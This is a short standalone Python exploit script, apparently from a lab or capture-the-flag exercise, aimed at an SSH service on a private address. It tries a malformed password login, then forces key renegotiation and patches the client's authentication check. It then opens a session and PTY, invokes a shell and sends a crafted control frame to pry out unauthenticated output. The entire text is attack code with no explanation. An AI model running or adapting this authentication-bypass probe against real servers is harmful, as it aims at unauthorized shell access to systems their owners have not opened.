import socket,time,paramiko
HOST,PORT="10.5.0.1",2222
identity=b"0"; mask=b"4294967295"; veof=b"\x04"
s=socket.create_connection((HOST,PORT),timeout=10)
t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
t.completion_event=None; t.start_client(timeout=10)
try: t.auth_password("-2","x")
except Exception as e: print("[1] -2:",type(e).__name__)
t.renegotiate_keys(); print("[2] rekey OK")
try: t.is_authenticated=lambda:True
except: pass
chan=t.open_session(timeout=10); print("[3] chan:",chan)
chan.get_pty(term="vt100",width=120,height=40)
try:
    chan.invoke_shell(); print("[4] shell invoked")
except Exception as e:
    print("[4] shell err:",type(e).__name__,e)
time.sleep(1.0)
# drain any initial banner
pre=b""
while chan.recv_ready(): pre+=chan.recv(65536)
print("[5] pre-frame bytes (%d):"%len(pre), repr(pre[:400]))
chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
print("[6] frame sent")
time.sleep(1.5)
buf=b""
end=time.time()+5
while time.time()<end:
    if chan.recv_ready(): buf+=chan.recv(65536)
    time.sleep(0.02)
print("[7] post-frame bytes (%d):"%len(buf))
print(repr(buf[:1500]))
t.close()
